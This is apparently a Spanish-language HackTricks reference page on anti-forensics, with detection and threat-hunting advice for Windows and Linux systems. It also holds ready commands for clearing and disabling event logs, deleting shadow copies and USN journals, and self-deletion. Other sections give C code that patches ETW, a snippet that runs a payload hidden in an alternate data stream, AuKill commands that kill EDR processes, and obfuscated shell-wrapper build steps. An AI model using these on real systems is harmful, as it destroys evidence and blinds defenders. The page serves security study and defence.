# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Técnicas antiforenses

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Marcas de tiempo

Un atacante podría estar interesado en **cambiar las marcas de tiempo de los archivos** para evitar ser detectado.\
Es posible encontrar las marcas de tiempo dentro de la MFT en los atributos `$STANDARD_INFORMATION` \_\_ y \_\_ `$FILE_NAME`.

Ambos atributos tienen 4 marcas de tiempo: **modificación**, **acceso**, **creación** y **modificación del registro MFT** (MACE o MACB).

El **Explorador de Windows** y otras herramientas muestran la información de **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp: herramienta antiforense

Esta herramienta **modifica** la información de las marcas de tiempo dentro de **`$STANDARD_INFORMATION`** **pero** **no** la información dentro de **`$FILE_NAME`**. Por lo tanto, es posible **identificar** **actividad** **sospechosa**.

### Usnjrnl

El **diario USN** (diario de números de secuencia de actualización) es una función de NTFS (sistema de archivos Windows NT) que registra los cambios del volumen. La herramienta [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) permite examinar estos cambios.

![TimeStomp: herramienta antiforense - Usnjrnl: El diario USN (diario de números de secuencia de actualización) es una función de NTFS (sistema de archivos Windows NT) que registra los cambios del volumen. El...](<../../images/image (801).png>)

La imagen anterior muestra la **salida** de la **herramienta** , donde se puede observar que se **realizaron algunos cambios** en el archivo.

### $LogFile

**Todos los cambios en los metadatos de un sistema de archivos quedan registrados** en un proceso conocido como [registro anticipado de escritura](https://en.wikipedia.org/wiki/Write-ahead_logging). Los metadatos registrados se conservan en un archivo llamado `**$LogFile**`, ubicado en el directorio raíz de un sistema de archivos NTFS. Se pueden usar herramientas como [LogFileParser](https://github.com/jschicht/LogFileParser) para analizar este archivo e identificar cambios.

![Usnjrnl - $LogFile: Todos los cambios en los metadatos de un sistema de archivos quedan registrados en un proceso conocido como registro anticipado de escritura. Los metadatos registrados se conservan en un archivo llamado $LogFile, ubicado en el directorio raíz...](<../../images/image (137).png>)

De nuevo, en la salida de la herramienta es posible ver que **se realizaron algunos cambios**.

Con la misma herramienta es posible identificar **en qué momento se modificaron las marcas de tiempo**:

![Usnjrnl - $LogFile: Con la misma herramienta es posible identificar en qué momento se modificaron las marcas de tiempo](<../../images/image (1089).png>)

- CTIME: hora de creación del archivo
- ATIME: hora de modificación del archivo
- MTIME: Fecha de modificación del registro MFT del archivo
- RTIME: Hora de acceso al archivo

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>Comparación de `$STANDARD_INFORMATION` y `$FILE_NAME`

Otra forma de identificar archivos modificados sospechosos sería comparar la hora de ambos atributos para detectar **discrepancias**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosegundos

Las marcas de tiempo de **NTFS** tienen una **precisión** de **100 nanosegundos**. Por lo tanto, encontrar archivos con marcas de tiempo como 2010-10-10 10:10:**00.000:0000 es muy sospechoso**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace: herramienta antiforense

Esta herramienta puede modificar los atributos `$STARNDAR_INFORMATION` y `$FILE_NAME`. Sin embargo, a partir de Windows Vista, es necesario que el sistema operativo esté en ejecución para modificar esta información.

## <span class="translation-source-anchor" id="data-hiding"></span>Ocultación de datos

NFTS utiliza clústeres y un tamaño mínimo de información. Esto significa que si un archivo ocupa un clúster y medio, **la mitad restante nunca se utilizará** hasta que se elimine el archivo. Entonces, es posible **ocultar datos en este espacio sobrante**.

Hay herramientas como slacker que permiten ocultar datos en este espacio «oculto». Sin embargo, un análisis de `$logfile` y `$usnjrnl` puede mostrar que se añadieron datos:

![SetMace: herramienta antiforense - Ocultación de datos: Hay herramientas como slacker que permiten ocultar datos en este espacio «oculto». Sin embargo, un análisis de $logfile y $usnjrnl puede mostrar que...](<../../images/image (1060).png>)

Entonces, es posible recuperar el espacio sobrante con herramientas como FTK Imager. Ten en cuenta que este tipo de herramienta puede guardar el contenido ofuscado o incluso cifrado.

## UsbKill

Esta herramienta **apagará el equipo si detecta algún cambio en los puertos USB** .\
Una forma de descubrirlo sería inspeccionar los procesos en ejecución y **revisar cada script de Python que se esté ejecutando**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Distribuciones Linux en vivo

Estas distribuciones se **ejecutan en la memoria** RAM. La única forma de detectarlas es **si el sistema de archivos NTFS está montado con permisos de escritura**. Si se monta solo con permisos de lectura, no será posible detectar la intrusión.

## <span class="translation-source-anchor" id="secure-deletion"></span>Eliminación segura

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Autoeliminación diferida en Windows

Una imagen de Windows en ejecución puede estar bloqueada mientras su proceso está activo. Un proceso puede delegar la eliminación a un proceso secundario `cmd.exe`, usar `choice` como temporizador y salir antes de que el intérprete de comandos ejecute `del`. La demora permite que el proceso original libere el identificador de su imagen; es necesario escribir la ruta completa entre comillas si contiene espacios.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Cuando esta cadena se proporciona directamente como argumento a `cmd.exe`, en lugar de escribirla desde otro indicador interactivo de `cmd`, usa `&` en lugar de `^&` y `>nul` en lugar de `^>nul`. Esto elimina la entrada del directorio; **no es un borrado seguro** y no elimina rastros de ejecución, tareas, diarios del sistema de archivos ni otros rastros forenses. Busca procesos secundarios de `cmd.exe` de corta duración cuya línea de comandos combine `choice /T`, `Del` y la ruta de imagen del proceso principal.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Configuración de Windows

Es posible deshabilitar varios métodos de registro de Windows para dificultar mucho más la investigación forense.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Deshabilitar marcas de tiempo: UserAssist

Esta clave del Registro mantiene las fechas y horas en que el usuario ejecutó cada archivo ejecutable.

Para deshabilitar UserAssist, se requieren dos pasos:

1. Establece en cero las dos claves del Registro `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` y `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled` para indicar que queremos deshabilitar UserAssist.
2. Borra las subclaves del Registro que tengan este aspecto: `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Deshabilitar marcas de tiempo: Prefetch

Esto guardará información sobre las aplicaciones ejecutadas con el objetivo de mejorar el rendimiento del sistema Windows. Sin embargo, también puede ser útil en las investigaciones forenses.

- Ejecuta `regedit`
- Selecciona la ruta del archivo `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Haz clic con el botón derecho en `EnablePrefetcher` y `EnableSuperfetch`
- Selecciona Modificar en cada uno para cambiar el valor de 1 (o 3) a 0
- Reinicia

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Deshabilitar marcas de tiempo: hora del último acceso

Cada vez que se abre una carpeta de un volumen NTFS en un servidor Windows NT, el sistema **actualiza un campo de marca de tiempo en cada carpeta enumerada**, llamado hora del último acceso. En un volumen NTFS con mucho uso, esto puede afectar al rendimiento.

1. Abre el Editor del Registro (Regedit.exe).
2. Ve a `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Busca `NtfsDisableLastAccessUpdate`. Si no existe, agrega este valor DWORD y establécelo en 1 para deshabilitar el proceso.
4. Cierra el Editor del Registro y reinicia el servidor.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Eliminar el historial de USB

Todas las **entradas de dispositivos USB** se almacenan en el Registro de Windows, bajo la clave **USBSTOR** , que contiene subclaves creadas cada vez que conectas un dispositivo USB a tu PC o portátil. Puedes encontrar esta clave aquí: H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Si la eliminas** , borrarás el historial de USB.\
También puedes usar la herramienta [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) para asegurarte de haberlos eliminado (y para eliminarlos).

Otro archivo que guarda información sobre los dispositivos USB es `setupapi.dev.log`, que se encuentra en `C:\Windows\INF`. También debería eliminarse.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Desactivar las instantáneas

**Mostrar** las instantáneas con `vssadmin list shadowstorage`\
**Eliminarlas** ejecutando `vssadmin delete shadow`

También puedes eliminarlas mediante la interfaz gráfica siguiendo los pasos propuestos en [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Para desactivar las instantáneas, sigue [estos pasos](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Abre el programa Servicios escribiendo «services» en el cuadro de búsqueda de texto después de hacer clic en el botón Inicio de Windows.
2. En la lista, busca «Volume Shadow Copy», selecciónalo y accede a Propiedades haciendo clic con el botón derecho.
3. Elige «Deshabilitado» en el menú desplegable «Tipo de inicio» y confirma el cambio haciendo clic en Aplicar y Aceptar.

También es posible modificar en el registro la configuración de qué archivos se copiarán en la instantánea `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Sobrescribir los archivos eliminados

- Puedes usar una **herramienta de Windows**: `cipher /w:C` Esto indicará a cipher que elimine todos los datos del espacio disponible sin usar de la unidad C.
- También puedes usar herramientas como [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Eliminar los registros de eventos de Windows

- Windows + R --> eventvwr.msc --> Expandir «Registros de Windows» --> Haz clic con el botón derecho en cada categoría y selecciona «Borrar registro»
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Desactivar los registros de eventos de Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- En la sección Servicios, desactiva el servicio «Registro de eventos de Windows»
- `WEvtUtil.exec clear-log` o `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Desactivar $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Manipulación avanzada de registros y rastros (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Registro de bloques de script y módulos de PowerShell

Las versiones recientes de Windows 10/11 y Windows Server conservan **abundantes artefactos forenses de PowerShell** en
`Microsoft-Windows-PowerShell/Operational` (eventos 4104/4105/4106).  
Los atacantes pueden desactivarlos o borrarlos sobre la marcha:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Los equipos de defensa deben supervisar los cambios en esas claves del registro y la eliminación masiva de eventos de PowerShell.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Parcheo de ETW (Event Tracing for Windows)

Los productos de seguridad de endpoints dependen en gran medida de ETW. Un método de evasión popular en 2024 consiste en
modificar en memoria `ntdll!EtwEventWrite`/`EtwEventWriteFull` para que todas las llamadas a ETW devuelvan `STATUS_SUCCESS`
sin emitir el evento:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Las PoC públicas (p. ej., `EtwTiSwallow`) implementan la misma primitiva en PowerShell o C++.  
Como el parche es **local al proceso**, es posible que los EDR que se ejecutan dentro de otros procesos no lo detecten.<sup>[[5]](#references)</sup>
Detección: comparar `ntdll` en memoria con la versión en disco, o interceptar antes del modo de usuario.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Resurgimiento de los flujos de datos alternativos (ADS)

En campañas de malware de 2023 (p. ej., los cargadores de **FIN12** ) se ha observado que preparan binarios de segunda fase
dentro de ADS para ocultarlos de los escáneres tradicionales:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Enumere los flujos con `dir /R`, `Get-Item -Stream *` o `streams64.exe` de Sysinternals.
Copiar el archivo anfitrión a FAT/exFAT o mediante SMB elimina el flujo oculto, lo que pueden aprovechar
los investigadores para recuperar la carga útil.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD y «AuKill» (2023)

Bring-Your-Own-Vulnerable-Driver se utiliza ahora habitualmente para la **antiforensia** en intrusiones
de ransomware.  
La herramienta de código abierto **AuKill** carga un controlador firmado, pero vulnerable (`procexp152.sys`), para
suspender o terminar sensores de EDR y de análisis forense **antes del cifrado y la destrucción de registros**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Después se elimina el controlador, dejando artefactos mínimos.<sup>[[1]](#references)</sup>  
Medidas de mitigación: habilite la lista de bloqueo de controladores vulnerables de Microsoft (HVCI/SAC)
y genere alertas cuando se creen servicios del kernel desde rutas en las que los usuarios puedan escribir.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Antiforensia en Linux: autoparcheo y C2 en la nube (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Autoparcheo de servicios comprometidos para reducir la detección (Linux)
Cada vez más, los adversarios «autoparchean» un servicio justo después de explotarlo, tanto para impedir que se vuelva a explotar como para suprimir las detecciones basadas en vulnerabilidades. La idea es reemplazar los componentes vulnerables por los binarios/JAR legítimos más recientes del proyecto original, de modo que los escáneres indiquen que el host está parcheado mientras se mantienen la persistencia y el C2.<sup>[[3]](#references)</sup>

Ejemplo: ejecución remota de código en Apache ActiveMQ OpenWire (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Tras la explotación, los atacantes descargaron JAR legítimos de Maven Central (repo1.maven.org), eliminaron los JAR vulnerables de la instalación de ActiveMQ y reiniciaron el agente.
- Esto cerró la vulnerabilidad de ejecución remota inicial y mantuvo otros puntos de acceso (cron, cambios en la configuración de SSH e implantes C2 independientes).

Ejemplo operativo (ilustrativo)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Consejos para el análisis forense y la búsqueda de amenazas
- Revise los directorios de servicio para detectar reemplazos de binarios/JAR no programados:
  - Debian/Ubuntu: `dpkg -V activemq` y compare los hashes y las rutas de los archivos con los de los repositorios espejo.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Busque versiones de JAR presentes en el disco que no pertenezcan al gestor de paquetes, o enlaces simbólicos actualizados por vías no habituales.
- Cronología: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` para correlacionar ctime/mtime con el periodo de la intrusión.
- Historial del shell/telemetría de procesos: indicios de uso de `curl`/`wget` para acceder a `repo1.maven.org` u otras CDN de artefactos inmediatamente después de la explotación inicial.
- Gestión de cambios: valida quién aplicó el «parche» y por qué, no solo que haya una versión parcheada.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 mediante servicios en la nube con tokens de portador y stagers anti análisis
Las técnicas observadas combinaban varias rutas C2 de larga duración y empaquetado anti análisis:<sup>[[3]](#references)</sup>
- Cargadores ELF de PyInstaller protegidos con contraseña para dificultar el análisis estático y en sandbox (p. ej., PYZ cifrado y extracción temporal en `/_MEI*`).
  - Indicadores: resultados de `strings`, como `PyInstaller`, `pyi-archive`, `PYZ-00.pyz` y `MEIPASS`.
  - Artefactos de ejecución: extracción en `/tmp/_MEI*` o en rutas personalizadas de `--runtime-tmpdir`.
- C2 respaldado por Dropbox que usa tokens OAuth Bearer codificados de forma fija
  - Indicadores de red: `api.dropboxapi.com` / `content.dropboxapi.com` con `Authorization: Bearer <token>`.
  - Busca en proxy/NetFlow/Zeek/Suricata conexiones HTTPS salientes a dominios de Dropbox desde cargas de trabajo de servidor que normalmente no sincronizan archivos.
- C2 paralelo/de respaldo mediante túneles (p. ej., Cloudflare Tunnel `cloudflared`), para mantener el control si se bloquea un canal.
  - IOC en los hosts: procesos/unidades de `cloudflared`, configuración en `~/.cloudflared/*.json` y conexiones salientes al puerto 443 de los nodos perimetrales de Cloudflare.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Persistencia y «reversión del endurecimiento» para mantener el acceso (ejemplos de Linux)
Los atacantes suelen combinar la aplicación de parches por cuenta propia con vías de acceso persistentes:<sup>[[3]](#references)</sup>
- Cron/Anacron: modificaciones del archivo auxiliar `0anacron` en cada directorio `/etc/cron.*/` para la ejecución periódica.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Reversión del endurecimiento de la configuración SSH: habilitar inicios de sesión como root y cambiar los shells predeterminados de cuentas con pocos privilegios.
  - Busca la habilitación del inicio de sesión como root:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Busca shells interactivos sospechosos en cuentas del sistema (p. ej., `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Artefactos de beacon con nombres aleatorios y cortos (8 caracteres alfabéticos), escritos en disco y que también se conectan a C2 en la nube:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Los defensores deben correlacionar estos artefactos con la exposición externa y los eventos de aplicación de parches a los servicios para descubrir la autorremediación antiforense utilizada para ocultar la explotación inicial.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Ejecución de shell estática integrada

Un envoltorio de script con un intérprete integrado y comandos implementados puede ejecutar operaciones de shell compatibles dentro de un solo ejecutable, en vez de iniciar `/bin/sh` y procesos de utilidades independientes. HimitsuShell compila un binario estático de musl de este tipo. A diferencia de los envoltorios [SHc](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), sus comandos integrados no necesitan iniciar el shell del host ni un proceso de utilidad independiente. Los comandos no compatibles pueden recurrir al shell del sistema.<sup>[[9]](#references)</sup>

Esto reduce la visibilidad de los procesos de shell y de los procesos secundarios `execve`.<sup>[[9]](#references)</sup> El proceso envoltorio y sus llamadas al sistema siguen siendo observables mediante puntos de seguimiento del kernel, por lo que la afirmación del proyecto de que es invisible incluso para el seguimiento del kernel no debe tomarse literalmente.<sup>[[9]](#references)[[11]](#references)</sup>

Para la compilación documentada para x86_64, conserva el nombre `launcher.sh` para la entrada y cópiala en el contenedor antes de compilar. El resultado es `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

El `compile.sh` público cifra el script con AES-256-CTR, cifra el valor de expiración y las claves/IV intermedias con AES-256-CBC, convierte los archivos cifrados en matrices de C con `xxd -i` y los enlaza con `lib.bc` usando `-static -s`. La clave y el IV de cifrado finales también están incrustados, por lo que esto ofrece resistencia a la extracción estática casual, no un secreto que nunca pueda recuperarse.<sup>[[10]](#references)</sup>

Los pases predeterminados de LLVM son `-sobf` y `-sub`. Edita `/var/work/compile.sh` antes de compilar para habilitar alternativas documentadas, como el aplanamiento del flujo de control (`fla`) o el flujo de control falso (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Prueba la compatibilidad de los scripts antes de confiar en este wrapper: el proyecto está dirigido a la sintaxis del shell POSIX, advierte que los scripts de Bash/Zsh pueden fallar y señala que los comandos ajenos a su conjunto integrado invocan el shell del sistema.<sup>[[9]](#references)</sup>

Para analizar el flujo de control aplanado, consulta [cómo sortear el flujo de control aplanado mediante un segmento de ejecución reducido](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Sophos X-Ops: AuKill, un controlador vulnerable convertido en arma para desactivar EDR (marzo de 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary: aplicar parches a EtwEventWrite para actuar con sigilo: detección y búsqueda de amenazas (junio de 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary: aplicar parches para lograr persistencia: cómo el malware Linux DripDropper se desplaza por la nube](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604: ejecución remota de código en Apache ActiveMQ OpenWire (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Ocultar .NET: ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs: descubre una variante de SectopRAT integrada en software legítimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn: comando choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn: comando del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [README de HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Script de compilación de HimitsuShell](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Histogramas de eventos del kernel de Linux y seguimiento de llamadas al sistema](https://docs.kernel.org/trace/histogram.html)
